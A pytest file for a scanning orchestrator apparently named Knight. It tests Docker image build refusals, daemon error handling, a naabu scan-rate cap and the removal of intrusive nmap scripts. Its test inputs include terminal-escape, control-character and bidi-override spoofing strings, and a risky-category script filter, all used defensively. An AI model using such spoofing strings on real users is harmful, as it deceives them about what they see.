        images.bake("box", tmp_path, daemon=daemon)
    assert not [a for a in seen if a[0] in ("build", "pull")]


def test_a_plain_build_on_knight_re_still_refuses(tmp_path, monkeypatch):
    # An image knight-re does not hold as the export saved it is refused, and nothing is
    # built. With no manifest beside LIMA_HOME, the refusal comes before any docker command.
    _bake_box(tmp_path)
    _lima_home(monkeypatch, tmp_path)
    monkeypatch.setattr(images.subprocess, "run", lambda cmd, **k: pytest.fail(f"a docker command ran: {cmd!r}"))
    with pytest.raises(images.ImageError, match=RE_REFUSED + r"box cannot be used there: .*manifest is missing; run knight re images export, then sandbox/vm/knight-re\.sh build$"):
        images.ready("box", tmp_path, daemon=daemons.Daemon("knight-re", RE_DAEMON))


NET_DAEMON = "unix:///x/knight-net/sock/docker.sock"
NET_REFUSED = (r"^image builds on knight-net are refused: its images come from knight net images export on the lanes daemon, "
               r"loaded by sandbox/vm/knight-net\.sh build \(decision 0020, as amended\); box was not built there$")


def test_every_build_on_knight_net_is_refused_and_names_the_export(tmp_path, monkeypatch):
    # knight-net runs under the run profile with no internet, and BuildKit fetches what a hostile registry names, so no
    # image is ever built there: neither one a call finds missing, nor an install, nor a bake. An image the build
    # phase loaded, under its tag and label, is used as it is.
    _bake_box(tmp_path)
    full = images.source_sha256("box", tmp_path)
    net = daemons.Daemon("knight-net", NET_DAEMON)
    seen = []
    loaded = []

    def fake(cmd, **kw):
        args = dockerargv.args(cmd)
        seen.append(args)
        assert kw.get("env") == net.env(), f"docker {args} ran without knight-net's placeholder environment"
        if args[:2] == ["image", "ls"]:
            return subprocess.CompletedProcess(cmd, 0, "", "")  # the tag is not there (images._labelled asks)
        if args[:2] == ["image", "inspect"]:
            return subprocess.CompletedProcess(cmd, 0, f"{loaded[0]}\n", "") if loaded else subprocess.CompletedProcess(cmd, 1, "", "Error: No such image\n")
        raise AssertionError(f"unexpected docker {args}")

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", fake)
    with pytest.raises(images.ImageError, match=NET_REFUSED):
        images.ready("box", tmp_path, daemon=net)
    # The label inspect, then the question whether the tag is there at all; nothing builds.
    assert [a[:2] for a in seen] == [["image", "inspect"], ["image", "ls"]]
    seen.clear()
    with pytest.raises(images.ImageError, match=NET_REFUSED):
        images.ready("box", tmp_path, daemon=net, installing=True)
    with pytest.raises(images.ImageError, match=NET_REFUSED):
        images.bake("box", tmp_path, daemon=net)
    assert seen == []
    loaded.append(full)
    assert images.ready("box", tmp_path, daemon=net) == f"knight-box:{full[:16]}"
    assert not [a for a in seen if a[0] in ("build", "pull", "load")]


def test_a_bake_whose_base_is_not_on_the_daemon_fetches_nothing(tmp_path, monkeypatch):
    _bake_box(tmp_path)
    seen, daemon = _re_daemon(monkeypatch, base_present=False)
    with pytest.raises(images.ImageError, match=rf"^cannot bake box: the base {BASE} is not on the knight-re daemon; it must already be there, since Knight fetches nothing"):
        images.bake("box", tmp_path, daemon=daemon)
    assert seen and not [a for a in seen if a[0] in ("build", "pull")]


def test_a_bake_on_a_hung_daemon_is_an_image_error(tmp_path, monkeypatch):
    _bake_box(tmp_path)

    def hung(cmd, **kw):
        raise subprocess.TimeoutExpired(cmd, kw["timeout"])

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", hung)
    with pytest.raises(daemons.DaemonTimeout, match=rf"did not finish in {daemons.INSPECT_SECONDS} seconds") as caught:
        images.bake("box", tmp_path, daemon=daemons.Daemon("knight-re", RE_DAEMON))
    assert isinstance(caught.value.__cause__, subprocess.TimeoutExpired)


# --- An id the daemon fails to give is never read as a missing image -------------------
# The first test below failed before images.image_id told Docker's "No such image" apart from any other failure.

DOWN = "Cannot connect to the Docker daemon at unix:///knight-test/docker.sock. Is the docker daemon running?"


def _inspect_fails(monkeypatch, stderr, ls=None):
    """A docker command line whose `image inspect --format {{.Id}}` exits 1 with `stderr`, and whose `image ls` for the
    tag answers `ls`, (exit, stdout); by default it fails as the inspect did, as a daemon that is down does."""

    def inspect(cmd, **kw):
        assert kw.get("timeout") == daemons.INSPECT_SECONDS
        if dockerargv.args(cmd)[:2] == ["image", "ls"]:
            assert dockerargv.args(cmd) == ["image", "ls", "-q", "--filter", "reference=knight-box:test"], cmd
            code, out = ls or (1, "")
            return subprocess.CompletedProcess(cmd, code, out, "" if ls else stderr)
        assert dockerargv.args(cmd) == ["image", "inspect", "--format", "{{.Id}}", "knight-box:test"], cmd
        return subprocess.CompletedProcess(cmd, 1, "", stderr)

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", inspect)


@pytest.mark.parametrize(("stderr", "said"), [
    (DOWN + "\n", DOWN),
    ("Error response from daemon: context deadline exceeded\n", "Error response from daemon: context deadline exceeded"),
    ("", "no reason given"),
], ids=["down", "deadline", "silent"])
def test_an_id_read_the_daemon_fails_raises_rather_than_read_as_no_image(monkeypatch, stderr, said):
    # A daemon that fails between images.ready and the id read did not say it lacks the image, so its failure is a
    # DaemonError, which the run loop refuses as infra_transient, never a None that a done call records as a null id.
    _inspect_fails(monkeypatch, stderr)
    daemon = daemons.lanes()
    with pytest.raises(daemons.DaemonError) as failed:
        images.image_id("knight-box:test", daemon=daemon)
    assert str(failed.value) == f"the Docker daemon {daemon.name} at {daemon.host} could not give the id of knight-box:test: {said}"


@pytest.mark.parametrize("stderr", ["Error: No such image: knight-box:test\n", "Error response from daemon: No such image: knight-box:test\n",
                                    "Error: knight-box:test: image not known\n", "Error: no such image: knight-box:test\n", ""],
                         ids=["docker", "docker-daemon", "podman", "another-case", "silent"])
def test_an_id_read_whose_image_ls_lists_nothing_reads_as_no_id_whatever_its_words(monkeypatch, stderr):
    # As in _labelled, a missing image is the one the daemon's
    # image ls, exiting 0, lists nothing for; the inspect's words decide nothing, so another engine's wording reads alike.
    _inspect_fails(monkeypatch, stderr, ls=(0, ""))
    assert images.image_id("knight-box:test", daemon=daemons.lanes()) is None


def test_an_id_read_that_fails_on_a_tag_the_daemon_lists_is_the_daemon_s_failure(monkeypatch):
    _inspect_fails(monkeypatch, "Error: No such image: knight-box:test\n", ls=(0, "1234567890ab\n"))
    daemon = daemons.lanes()
    with pytest.raises(daemons.DaemonError) as failed:
        images.image_id("knight-box:test", daemon=daemon)
    assert str(failed.value) == f"the Docker daemon {daemon.name} at {daemon.host} could not give the id of knight-box:test: Error: No such image: knight-box:test"


@pytest.mark.parametrize(("digests", "found"), [("", None), (f"sha256:{'e' * 64}\n", None), (f"sha256:{'e' * 64}\nsha256:{'d' * 64}\n", "listed")],
                         ids=["no-image-of-the-repository", "another-digest", "the-digest"])
def test_an_id_read_of_a_reference_pinned_by_digest_asks_the_repository_s_digests(monkeypatch, digests, found):
    # Measured on Docker 29.10.1: image ls --filter reference=<name:tag@digest> lists nothing even for an image that is
    # there, so a pinned reference is asked by its repository, with the digest column, and its digest looked for whole.
    wanted = f"example.test/juice-shop:v20.4.0@sha256:{'d' * 64}"
    asked = []

    def docker(cmd, **kw):
        args = dockerargv.args(cmd)
        asked.append(args[:2])
        if args[:2] == ["image", "ls"]:
            assert args == ["image", "ls", "--digests", "--no-trunc", "--filter", "reference=example.test/juice-shop", "--format", "{{.Digest}}"], args
            return subprocess.CompletedProcess(cmd, 0, digests, "")
        return subprocess.CompletedProcess(cmd, 1, "", "Error: something else\n")

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", docker)
    if found is None:
        assert images.image_id(wanted, daemon=daemons.lanes()) is None
    else:
        with pytest.raises(daemons.DaemonError, match="Error: something else$"):
            images.image_id(wanted, daemon=daemons.lanes())
    assert asked == [["image", "inspect"], ["image", "ls"]]


# --- What an id read the daemon fails says, and what reaches the record ------------------
# The cap, the control character, the byte that is not UTF-8 and the timeout tests below failed before images.image_id
# cleaned the daemon's line with parse.clean, decoded its stderr with replacement and raised a DaemonError on a timeout.


def _said(monkeypatch, stderr):
    """The reason images.image_id gives for an id read that exits 1 with `stderr`."""
    _inspect_fails(monkeypatch, stderr)
    with pytest.raises(daemons.DaemonError) as failed:
        images.image_id("knight-box:test", daemon=daemons.lanes())
    return str(failed.value).split("could not give the id of knight-box:test: ", 1)[1]


def as_subprocess_gives(cmd, kw, code, stderr: bytes):
    """What subprocess.run returns for a command that exits `code` with these stderr bytes, under the keywords it was given.

    In text mode subprocess decodes strictly unless `errors` says otherwise, so a byte that is not UTF-8 raises
    UnicodeDecodeError, as it does on a real daemon; with no text mode it returns the bytes.
    """
    if kw.get("text") or kw.get("universal_newlines") or kw.get("encoding") or kw.get("errors"):
        return subprocess.CompletedProcess(cmd, code, "", stderr.decode(kw.get("encoding") or "utf-8", kw.get("errors") or "strict"))
    return subprocess.CompletedProcess(cmd, code, b"", stderr)


def test_an_id_read_failure_names_the_last_stderr_line_only(monkeypatch):
    stderr = "WARNING: a first line\nerror during connect: a second line\n" + DOWN + "\n"
    assert _said(monkeypatch, stderr) == DOWN


def test_an_id_read_failure_ignores_blank_lines_around_the_reason(monkeypatch):
    assert _said(monkeypatch, "\n\n" + DOWN + "\n\n\n") == DOWN


@pytest.mark.parametrize("stderr", ["\n", "  \n\t\n", "   ", "\x1b\x07‮\n"], ids=["newline", "blank-lines", "spaces", "controls-only"])
def test_an_id_read_failure_with_no_readable_stderr_gives_no_reason(monkeypatch, stderr):
    assert _said(monkeypatch, stderr) == "no reason given"


@pytest.mark.parametrize("length", [255, 256, 257, 450])
def test_an_id_read_failure_reason_is_capped_at_its_first_256_characters(monkeypatch, length):
    # parse.clean's cap, as every other line a daemon writes into a record: the head of the line, where Docker names the fault.
    line = "".join(chr(ord("a") + i % 26) for i in range(length))
    assert _said(monkeypatch, "prefix\n" + line + "\n") == line[:256]


def test_a_no_such_image_in_another_case_is_a_daemon_failure_not_a_missing_image(monkeypatch):
    # A failed inspect on a daemon whose image ls fails too is the daemon's, whatever its words.
    assert _said(monkeypatch, "Error: no such image: knight-box:test\n") == "Error: no such image: knight-box:test"


@pytest.mark.parametrize(("stderr", "said"), [
    ("Error response from daemon: \x1b]8;;https://example.com/\x07click\x1b]8;;\x07 here\n", "Error response from daemon: ]8;;https://example.com/click]8;; here"),
    ("Error response from daemon: bell\x07 and nul\x00 inside\n", "Error response from daemon: bell and nul inside"),
    ("Error response from daemon: ‮gnp.exe and ⁦isolate⁩\n", "Error response from daemon: gnp.exe and isolate"),
], ids=["osc8-link", "bel-nul", "bidi"])
def test_an_id_read_failure_reason_carries_no_control_or_bidi_character(monkeypatch, stderr, said):
    # The reason goes into the call's sealed record and its chain entry, and the daemon that wrote it may be knight-re's,
    # whose root Knight does not trust: no terminal escape, hyperlink, bell, NUL or direction override gets through.
    assert _said(monkeypatch, stderr) == said


def _inspect_writes(monkeypatch, stderr: bytes, listed=None):
    def inspect(cmd, **kw):
        if dockerargv.args(cmd)[:2] == ["image", "ls"]:
            return as_subprocess_gives(cmd, kw, 1, stderr) if listed is None else subprocess.CompletedProcess(cmd, 0, listed, "")
        assert dockerargv.args(cmd) == ["image", "inspect", "--format", "{{.Id}}", "knight-box:test"], cmd
        return as_subprocess_gives(cmd, kw, 1, stderr)

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", inspect)


def test_an_id_read_failure_with_a_byte_that_is_not_utf8_is_a_daemon_error(monkeypatch):
    # A daemon's stderr is not checked to be UTF-8, so a stray byte reads as U+FFFD and the failure is the DaemonError
    # the run loop refuses as infra_transient, never a UnicodeDecodeError no caller catches.
    _inspect_writes(monkeypatch, b"Error response from daemon: bad \xff byte\n")
    daemon = daemons.lanes()
    with pytest.raises(daemons.DaemonError) as failed:
        images.image_id("knight-box:test", daemon=daemon)
    assert str(failed.value) == f"the Docker daemon {daemon.name} at {daemon.host} could not give the id of knight-box:test: Error response from daemon: bad � byte"


def test_a_no_such_image_beside_a_byte_that_is_not_utf8_still_reads_as_no_id(monkeypatch):
    _inspect_writes(monkeypatch, b"\xff\nError: No such image: knight-box:test\n", listed="")
    assert images.image_id("knight-box:test", daemon=daemons.lanes()) is None


def test_an_id_read_on_a_daemon_that_does_not_answer_is_a_daemon_error(monkeypatch):
    # A daemon that does not answer in time has not said it lacks the image, nor given a bad id: it is the daemon's
    # failure, which the run loop refuses as infra_transient, as it does a daemon that answers with an error.
    def hung(cmd, **kw):
        assert dockerargv.args(cmd) == ["image", "inspect", "--format", "{{.Id}}", "knight-box:test"], cmd
        raise subprocess.TimeoutExpired(cmd, kw["timeout"])

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", hung)
    daemon = daemons.lanes()
    with pytest.raises(daemons.DaemonTimeout) as failed:
        images.image_id("knight-box:test", daemon=daemon)
    assert str(failed.value) == (
        f"the Docker daemon {daemon.name} at {daemon.host} did not give the id of knight-box:test in {daemons.INSPECT_SECONDS} seconds;"
        " check that the Docker daemon answers, then run knight doctor"
    )
    assert isinstance(failed.value.__cause__, subprocess.TimeoutExpired)


# --- containers/naabu/Dockerfile: the build uses the rate it is given ---------------------------------------------

NAABU_RAISE = "} else if !privileges.IsPrivileged && !options.RateSet && options.Rate == DefaultRateSynScan {"


def _validate_go(raises):
    """The rate check of naabu 2.8.0 pkg/runner/validate.go, with the unprivileged raise `raises` times."""
    raise_lines = f"\t{NAABU_RAISE}\n\t\toptions.Rate = DefaultRateConnectScan\n" * raises
    return f'\tif options.Rate == 0 {{\n\t\treturn errkit.Wrap(errZeroValue, "rate")\n{raise_lines}\t}}\n'


def _dockerfile_runs(folder):
    """Each RUN line of <folder>/Dockerfile with its continuation lines joined, less a leading --network=none, which is
    Docker's and not the shell's, and the WORKDIR it runs in."""
    workdir, runs = "/", []
    for line in (layout.folder(folder, REPO) / "Dockerfile").read_text().replace("\\\n", " ").splitlines():
        if line.startswith("WORKDIR "):
            workdir = line.split(None, 1)[1].strip()
        elif line.startswith("RUN "):
            runs.append((workdir, line[len("RUN "):].removeprefix("--network=none ")))
    return runs


def _naabu_rate_patch():
    patches = [(workdir, run) for workdir, run in _dockerfile_runs("naabu") if "sed " in run and "validate.go" in run]
    assert len(patches) == 1, "containers/naabu/Dockerfile has no single RUN line that edits validate.go"
    assert patches[0][0] == "/src/naabu/pkg/runner", patches[0][0]
    return patches[0][1]


def test_naabus_build_drops_the_raise_of_an_unprivileged_rate_of_1000_to_1500(tmp_path):
    # naabu 2.7.0 pkg/runner/validate.go turned -rate 1000 into 1500 when it ran unprivileged, which is how Knight runs
    # it (user 65534, every capability dropped), so a scope rate of 1000 would have sent 1500 connects a second. 2.8.0
    # spares a rate the command line set. The build drops the branch either way, so nothing raises Knight's rate.
    (tmp_path / "validate.go").write_text(_validate_go(1))
    done = subprocess.run(["sh", "-c", _naabu_rate_patch()], check=False, cwd=tmp_path, capture_output=True, text=True, timeout=30)
    assert done.returncode == 0, done.stderr
    patched = (tmp_path / "validate.go").read_text()
    assert NAABU_RAISE not in patched
    assert patched == _validate_go(1).replace(NAABU_RAISE, "} else if false {")
    assert sorted(p.name for p in tmp_path.iterdir()) == ["validate.go"]


@pytest.mark.parametrize("raises", [0, 2])
def test_naabus_build_fails_when_the_rate_raise_does_not_match_exactly_once(tmp_path, raises):
    # A release that moves, rewrites or drops the line fails the build, so the patch never edits the wrong code and is
    # removed once upstream no longer raises the rate.
    (tmp_path / "validate.go").write_text(_validate_go(raises))
    done = subprocess.run(["sh", "-c", _naabu_rate_patch()], check=False, cwd=tmp_path, capture_output=True, text=True, timeout=30)
    assert done.returncode != 0
    assert (tmp_path / "validate.go").read_text() == _validate_go(raises)


def test_naabus_build_compiles_the_patched_copy_with_every_module_pinned():
    # The module cache is read only, so the build patches a copy of the naabu module and points a replace in the
    # image's copy of go.mod at it; the committed go.mod and go.sum stay as they are, -mod=readonly still refuses a
    # module go.sum does not list, and GOTOOLCHAIN=local still keeps Go from fetching a toolchain.
    text = (REPO / "containers/naabu" / "Dockerfile").read_text()
    assert "ENV CGO_ENABLED=1 GOFLAGS=-mod=readonly GOTOOLCHAIN=local GOPROXY=https://proxy.golang.org\n" in text
    # Every module go.mod names is downloaded once, from the module proxy alone, and go.sum is held unchanged across
    # the download; every later step is sealed. The copy lands in /src/naabu, the folder the
    # patch edits, and the build runs in /src, where the replace's ./naabu is that folder and go.mod and go.sum are
    # this folder's own.
    pairs = _dockerfile_runs("naabu")
    runs = [run for _, run in pairs]
    download = runs.index("go mod download")
    assert runs[download + 1] == "cmp go.sum /knight/go.sum && go mod verify"
    copy = next(run for run in runs if run.startswith("cp -R "))
    assert [step.strip() for step in copy.split(" && ")] == [
        """cp -R "$(go list -m -f '{{.Dir}}' github.com/projectdiscovery/naabu/v2)" naabu""",
        "chmod -R u+w naabu",
    ], copy
    build = next(run for run in runs if "go build" in run and "/out/naabu" in run)
    assert [step.strip() for step in build.split(" && ")] == [
        "go mod edit -replace=github.com/projectdiscovery/naabu/v2=./naabu",
        "GOPROXY=off go build -trimpath -ldflags='-s -w' -o /out/naabu github.com/projectdiscovery/naabu/v2/cmd/naabu",
    ], build
    assert pairs[download][0] == pairs[runs.index(copy)][0] == pairs[runs.index(build)][0] == "/src"
    assert "go work" not in text
    assert runs.index(build) > runs.index(_naabu_rate_patch()) > runs.index(copy) > download



def _naabu_rate_sites():
    checks = [(workdir, run) for workdir, run in _dockerfile_runs("naabu") if "DefaultRateConnectScan" in run]
    assert len(checks) == 1, "containers/naabu/Dockerfile has no single RUN line that checks where DefaultRateConnectScan is named"
    assert checks[0][0] == "/src/naabu", checks[0][0]
    return checks[0][1]


def _naabu_tree(path, extra=None):
    runner = path / "pkg" / "runner"
    runner.mkdir(parents=True)
    (runner / "default.go").write_text("const (\n\tDefaultRateSynScan     = 1000\n\tDefaultRateConnectScan = 1500\n)\n")
    (runner / "validate.go").write_text(_validate_go(1))
    (runner / "timing_test.go").write_text("\trequire.Equal(t, DefaultRateConnectScan, o.Rate)\n")
    (runner / "timing.go").write_text("\t3: {rate: DefaultRateSynScan},\n")
    (path / "README.md").write_text("-rate defaults to DefaultRateConnectScan without root\n")
    for name, body in (extra or {}).items():
        (path / name).parent.mkdir(parents=True, exist_ok=True)
        (path / name).write_text(body)


def test_naabus_build_reads_the_connect_rate_in_default_go_and_validate_go_only(tmp_path):
    # In naabu 2.8.0 only pkg/runner/default.go, which defines it, and validate.go, the branch the patch drops, name
    # DefaultRateConnectScan outside its tests, so the patch removes the only place that raises the rate to it.
    _naabu_tree(tmp_path)
    done = subprocess.run(["sh", "-c", _naabu_rate_sites()], check=False, cwd=tmp_path, capture_output=True, text=True, timeout=30)
    assert done.returncode == 0, done.stderr


@pytest.mark.parametrize(
    "extra",
    [
        {"pkg/scan/connect.go": "\toptions.Rate = runner.DefaultRateConnectScan\n"},
        {"pkg/runner/options.go": "\tflagSet.IntVar(&options.Rate, \"rate\", DefaultRateConnectScan, \"\"),\n"},
        {"pkg/runner/default.go": "const DefaultRateSynScan = 1000\n"},
    ],
    ids=["a second package names it", "a second runner file names it", "default.go no longer names it"],
)
def test_naabus_build_fails_when_the_connect_rate_is_named_anywhere_else(tmp_path, extra):
    # A release that sets the rate to DefaultRateConnectScan in a second place, or moves the constant, fails the build
    # until its rate handling is read again.
    _naabu_tree(tmp_path, extra)
    done = subprocess.run(["sh", "-c", _naabu_rate_sites()], check=False, cwd=tmp_path, capture_output=True, text=True, timeout=30)
    assert done.returncode != 0


def test_naabus_build_checks_the_connect_rate_on_the_copy_it_patches():
    runs = [run for _, run in _dockerfile_runs("naabu")]
    copy = next(run for run in runs if run.startswith("cp -R "))
    assert runs.index(copy) < runs.index(_naabu_rate_sites()) < runs.index(_naabu_rate_patch())

# --- containers/nmap/Dockerfile: no version script in a riskier category ships --------------------------------------

# Lines of nmap 7.993's scripts/script.db: two safe version scripts, a brute script outside the version category, and
# the two version scripts that are in a riskier category as well.
NMAP_SCRIPT_DB = [
    'Entry { filename = "afp-brute.nse", categories = { "brute", "intrusive", } }\n',
    'Entry { filename = "http-server-header.nse", categories = { "version", } }\n',
    'Entry { filename = "iec61850-mms.nse", categories = { "discovery", "intrusive", "version", } }\n',
    'Entry { filename = "snmp-info.nse", categories = { "default", "safe", "version", } }\n',
    'Entry { filename = "wdb-version.nse", categories = { "default", "discovery", "safe", "version", "vuln", } }\n',
]
NMAP_RISKY = ("iec61850-mms.nse", "wdb-version.nse")


def _nmap_scripts_check():
    checks = [(workdir, run) for workdir, run in _dockerfile_runs("nmap") if "script.db" in run]
    assert len(checks) == 1, "containers/nmap/Dockerfile has no single RUN line that edits script.db"
    assert checks[0][0] == "/out/usr/share/nmap/scripts", checks[0][0]
    return checks[0][1]


def _nmap_scripts(path, db):
    (path / "script.db").write_text("".join(db))
    for name in ("afp-brute.nse", "http-server-header.nse", "snmp-info.nse", *NMAP_RISKY):
        (path / name).write_text("-- a script\n")


def test_nmaps_build_ships_no_version_script_that_is_also_intrusive_or_vuln(tmp_path):
    # -sV runs every script in nmap's version category against the open ports it finds, and no profile can pick
    # another, so the version category is all the scripting a call reaches. In 7.993 iec61850-mms is also intrusive
    # and wdb-version also vuln; the build removes both and their script.db lines and leaves the rest as it was.
    _nmap_scripts(tmp_path, NMAP_SCRIPT_DB)
    done = subprocess.run(["sh", "-c", _nmap_scripts_check()], check=False, cwd=tmp_path, capture_output=True, text=True, timeout=30)
    assert done.returncode == 0, done.stderr
    assert (tmp_path / "script.db").read_text() == "".join(line for line in NMAP_SCRIPT_DB if not any(f'"{n}"' in line for n in NMAP_RISKY))
    assert sorted(p.name for p in tmp_path.iterdir()) == ["afp-brute.nse", "http-server-header.nse", "script.db", "snmp-info.nse"]


@pytest.mark.parametrize("category", ["intrusive", "vuln", "dos", "exploit", "brute"])
def test_nmaps_build_fails_on_a_new_version_script_in_a_riskier_category(tmp_path, category):
    # A release that adds such a script, or moves one into the version category, fails the build until it is read and
    # either removed too or put on the allowlist the RUN line names, which is empty.
    added = f'Entry {{ filename = "new-info.nse", categories = {{ "discovery", "{category}", "version", }} }}\n'
    _nmap_scripts(tmp_path, [*NMAP_SCRIPT_DB, added])
    done = subprocess.run(["sh", "-c", _nmap_scripts_check()], check=False, cwd=tmp_path, capture_output=True, text=True, timeout=30)
    assert done.returncode != 0
    assert "new-info.nse" in done.stderr
    run = _nmap_scripts_check()
    assert re.match(r"allowed='' +&& ", run), run
    _nmap_scripts(tmp_path, [*NMAP_SCRIPT_DB, added])
    allowing = run.replace("allowed=''", "allowed='new-info.nse'", 1)
    done = subprocess.run(["sh", "-c", allowing], check=False, cwd=tmp_path, capture_output=True, text=True, timeout=30)
    assert done.returncode == 0, done.stderr


@pytest.mark.parametrize(
    "db, gone",
    [
        (NMAP_SCRIPT_DB, "iec61850-mms.nse"),
        ([line for line in NMAP_SCRIPT_DB if "wdb-version" not in line], None),
        ([line.replace(", categories", ",\n  categories") for line in NMAP_SCRIPT_DB], None),
        ([line for line in NMAP_SCRIPT_DB if '"version"' not in line], None),
    ],
    ids=["a removed script is missing", "its script.db line is missing", "an entry spans two lines", "no version entry"],
)
def test_nmaps_build_fails_when_script_db_is_not_as_read(tmp_path, db, gone):
    # A release that renames or drops either script, or writes script.db in another shape, fails the build, so the
    # check is never passed by a file it cannot read.
    _nmap_scripts(tmp_path, db)
    if gone:
        (tmp_path / gone).unlink()
    done = subprocess.run(["sh", "-c", _nmap_scripts_check()], check=False, cwd=tmp_path, capture_output=True, text=True, timeout=30)
    assert done.returncode != 0


def test_nmaps_scripts_check_runs_on_the_installed_tree_the_image_copies():
    text = (REPO / "containers/nmap" / "Dockerfile").read_text()
    # The stages: nmap's build, the in-image wrapper's build, the final image.
    _, build, wrapper, final = text.split("\nFROM ")
    assert wrapper.startswith("golang:") and "script.db" not in wrapper
    assert "make install DESTDIR=/out" in build
    assert build.index("make install DESTDIR=/out") < build.index("script.db")
    assert "COPY --from=build /out/usr/share/nmap /usr/share/nmap\n" in final
    assert "script.db" not in final


# The docker image inspect a call waits on is named in flight (observe.py), on the worker thread
# the call is bound to, and only there.
CALL_ID = "0123456789abcdef0123456789abcdef"


@contextlib.contextmanager
def _bound(engagement="eng-1"):
    """Bind CALL_ID on this thread for the block, and unbind it after, whatever the block does."""
    observe.bind(CALL_ID, engagement)
    try:
        yield
    finally:
        observe.unbind()


def _canary_box(tmp_path):
    (tmp_path / "containers/canarybox").mkdir(parents=True, exist_ok=True)
    (tmp_path / "containers/canarybox" / "Dockerfile").write_text("FROM scratch\n")


@pytest.mark.usefixtures("threads_end_with_their_test")
def test_docker_image_inspect_is_named_in_flight_for_a_bound_thread_while_it_runs(tmp_path, monkeypatch):
    _canary_box(tmp_path)
    full = images.source_sha256("canarybox", tmp_path)
    inside, release = threading.Event(), threading.Event()

    def hung(cmd, **kw):
        assert dockerargv.sub(cmd) == "image"
        inside.set()
        assert release.wait(10), "the test never let the inspect go"
        return subprocess.CompletedProcess(cmd, 0, stdout=full + "\n", stderr="")

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", hung)
    got = []

    def worker():
        with _bound():
            got.append(images.ready("canarybox", tmp_path, daemon=daemons.lanes()))

    thread = threading.Thread(target=worker, name="images-worker")
    thread.start()
    try:
        assert inside.wait(10)
        found = observe.read()
        assert found.skipped == 0
        assert [(r["call_id"], r["engagement"], r["label"], r["pid"]) for r in found.records] == [
            (CALL_ID, "eng-1", "docker image inspect", os.getpid())]
    finally:
        release.set()
        thread.join(10)
    assert got == [f"knight-canarybox:{full[:16]}"]
    assert observe.read() == observe.Found([], 0)


def test_the_in_flight_file_is_gone_when_the_inspect_times_out_and_the_image_error_is_unchanged(tmp_path, monkeypatch):
    _canary_box(tmp_path)
    seen = []

    def hung(cmd, **kw):
        seen.append([r["label"] for r in observe.read().records])
        if kw.get("timeout") is None:
            raise AssertionError(f"docker {dockerargv.sub(cmd)} has no time limit and would hang")
        raise subprocess.TimeoutExpired(cmd, kw["timeout"])

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", hung)
    wanted = images.tag("canarybox", tmp_path)
    with _bound(), pytest.raises(daemons.DaemonTimeout) as caught:
        images.ready("canarybox", tmp_path, daemon=daemons.lanes())
    assert str(caught.value) == (f"docker image inspect of {wanted} did not finish in {daemons.INSPECT_SECONDS} seconds, so nothing was "
                                 "built; check that the Docker daemon answers, then run knight doctor")
    assert isinstance(caught.value.__cause__, subprocess.TimeoutExpired)
    assert seen == [["docker image inspect"]]
    assert observe.read() == observe.Found([], 0)
    assert list((paths.home() / "run" / "inflight").iterdir()) == []


def test_an_unbound_thread_writes_no_file_for_the_inspect(tmp_path, monkeypatch):
    _canary_box(tmp_path)
    full = images.source_sha256("canarybox", tmp_path)
    calls = []

    def answers(cmd, **kw):
        calls.append(dockerargv.sub(cmd))
        return subprocess.CompletedProcess(cmd, 0, stdout=full + "\n", stderr="")

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", answers)
    monkeypatch.setattr(paths, "replace_volatile", lambda *a: pytest.fail("an unbound inspect wrote an in-flight file"))
    assert images.ready("canarybox", tmp_path, daemon=daemons.lanes()) == f"knight-canarybox:{full[:16]}"
    assert calls == ["image"]
    assert not (paths.home() / "run").exists()


def test_the_inspect_file_holds_no_argument_of_the_command(tmp_path, monkeypatch):
    _canary_box(tmp_path)
    full = images.source_sha256("canarybox", tmp_path)
    raws, argvs = [], []

    def answers(cmd, **kw):
        argvs.append(list(cmd))
        raws.append((paths.home() / "run" / "inflight" / f"{CALL_ID}.json").read_bytes())
        return subprocess.CompletedProcess(cmd, 0, stdout=full + "\n", stderr="")

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", answers)
    with _bound():
        images.ready("canarybox", tmp_path, daemon=daemons.lanes())
    [raw], [argv] = raws, argvs
    assert set(json.loads(raw)) == {"v", "call_id", "engagement", "stage", "label", "since", "pid", "started"}
    # Every word of the command but the two its label names, the folder, its path and the hash among them.
    words = [w for w in argv if w not in ("image", "inspect")] + [full, full[:16], "canarybox", str(tmp_path)]
    assert "--format" in words and any("knight-canarybox:" in w for w in words)
    for word in words:
        assert word.encode() not in raw, word


def _wrapper_stage_and_base(dockerfile: Path) -> tuple[str, str]:
    """A Dockerfile's `wrapper` stage, from its FROM line to the blank line after it, and its last FROM line. A RUN's
    --network=none is left out: it is Docker's, not the build's, and naabu's folder, which supply._go_runs holds to
    sealed steps, runs the same standard library build with GOPROXY=off sealed."""
    text = dockerfile.read_text()
    stages = re.findall(r"(?m)^FROM [^\n]* AS wrapper\n(?:[^\n]+\n)*", text)
    assert len(stages) == 1, f"{dockerfile} has {len(stages)} wrapper stages"
    return stages[0].replace("\nRUN --network=none ", "\nRUN "), re.findall(r"(?m)^FROM [^\n]*$", text)[-1]


def test_the_wrapper_probe_builds_the_wrapper_as_nmap_and_naabu_do_and_the_raise_steps_name_it():
    # tests/live/images/wrapper-probe/Dockerfile carries a copy of nmap's wrapper stage and of the
    # Alpine base, which Dependabot does not watch, so the lab job proves the wrapper the images ship only while the
    # copies match, and the raise steps in docs/tools/scout.md name the probe beside the two Dockerfiles.
    probe = REPO / "tests" / "live" / "images" / "wrapper-probe" / "Dockerfile"
    stage, base = _wrapper_stage_and_base(probe)
    for folder in ("nmap", "naabu"):
        assert (stage, base) == _wrapper_stage_and_base(layout.folder(folder, REPO) / "Dockerfile"), f"the wrapper probe's builder or base differs from {folder}/Dockerfile's"
